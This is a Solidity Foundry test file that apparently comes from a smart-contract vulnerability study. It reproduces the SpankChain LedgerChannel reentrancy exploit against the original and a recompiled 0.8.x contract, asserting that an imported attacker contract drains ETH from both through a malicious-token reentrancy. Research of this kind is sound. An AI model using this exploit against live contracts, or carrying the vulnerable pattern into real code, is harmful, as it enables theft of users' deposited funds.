// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "../../helpers/SnapshotHelper.sol";
import "../../../src/smartbugs/spank_chain_payment/spank_chain_payment.upgraded.sol";
import "../../../src/smartbugs/spank_chain_payment/LedgerChannel_Attacker.sol";

contract Test_spank_chain_payment is SnapshotHelper {
    LedgerChannel public upgraded;
    ILedgerChannel public original;
    LedgerChannel_Attacker public attackerUpgraded;
    LedgerChannel_Attacker public attackerOriginal;

    string private _configToml = vm.readFile("src/smartbugs/spank_chain_payment/config.toml");
    uint256 ATTACK_AMOUNT;

    function setUp() public {
        // Load test parameters from config.toml
        ATTACK_AMOUNT = vm.parseTomlUint(_configToml, ".test.attack_amount_finney") * 1e15;

        // Deploy upgraded (0.8.x) version
        upgraded = new LedgerChannel();

        // Deploy original (0.4.x) version via artifact
        address originalAddr = deployCode("src/smartbugs/spank_chain_payment/spank_chain_payment.original.sol:LedgerChannel");
        original = ILedgerChannel(originalAddr);

        // Fund contracts with ETH (simulating other users' channel deposits)
        vm.deal(address(upgraded), 10 ether);
        vm.deal(address(original), 10 ether);

        // Skip timelock (timestamp and block number)
        vm.warp(block.timestamp + 2 weeks);
        vm.roll(block.number + 1);

        uint256 maxAttacks = vm.parseTomlUint(_configToml, ".test.max_attacks");

        // Deploy attacker contracts
        attackerUpgraded = new LedgerChannel_Attacker(address(upgraded), maxAttacks);
        attackerOriginal = new LedgerChannel_Attacker(address(original), maxAttacks);
    }

    /// @notice Original 
    function test_AttackSucceeds_OnOriginal() public {
        vm.deal(address(attackerOriginal), ATTACK_AMOUNT);

        // Initial
        uint256 contractInitial = address(original).balance;
        uint256 attackerInitial = address(attackerOriginal).balance;

        attackerOriginal.prepare();

        vm.warp(block.timestamp + 1);
        vm.roll(block.number + 1);

        // Before
        uint256 contractBefore = address(original).balance;
        uint256 attackerBefore = address(attackerOriginal).balance;
        uint256 getterBefore = attackerOriginal.channelEthBalance();

        attackerOriginal.execute();

        // results
        _emitEvidenceTriple(
            "Victim_balance",
            contractInitial,
            contractBefore,
            address(original).balance
        );
        _emitEvidenceTriple(
            "Attacker_balance",
            attackerInitial,
            attackerBefore,
            address(attackerOriginal).balance
        );
        _emitEvidenceTriple("Victim_channelEthBalance", 0, getterBefore, attackerOriginal.channelEthBalance());

        assertGt(
            address(attackerOriginal).balance,
            ATTACK_AMOUNT,
            "Attacker should profit via MaliciousToken reentrancy"
        );
        assertLt(
            address(original).balance,
            contractBefore,
            "Original contract should lose ETH"
        );
    }

    /// @notice 0.8.x
    function test_AttackAlsoSucceeds_OnUpgraded() public {
        vm.deal(address(attackerUpgraded), ATTACK_AMOUNT);

        // Initial 
        uint256 contractInitial = address(upgraded).balance;
        uint256 attackerInitial = address(attackerUpgraded).balance;

        attackerUpgraded.prepare();

        vm.warp(block.timestamp + 1);
        vm.roll(block.number + 1);

        // Before
        uint256 contractBefore = address(upgraded).balance;
        uint256 attackerBefore = address(attackerUpgraded).balance;
        uint256 getterBefore = attackerUpgraded.channelEthBalance();

        attackerUpgraded.execute();

        // results
        _emitEvidenceTriple(
            "Victim_balance",
            contractInitial,
            contractBefore,
            address(upgraded).balance
        );
        _emitEvidenceTriple(
            "Attacker_balance",
            attackerInitial,
            attackerBefore,
            address(attackerUpgraded).balance
        );
        _emitEvidenceTriple("Victim_channelEthBalance", 0, getterBefore, attackerUpgraded.channelEthBalance());

        assertGt(
            address(attackerUpgraded).balance,
            ATTACK_AMOUNT,
            "Attack should still succeed on upgraded (MaliciousToken reentrancy)"
        );
        assertLt(
            address(upgraded).balance,
            contractBefore,
            "Upgraded contract should lose ETH via MaliciousToken reentrancy"
        );
    }
}
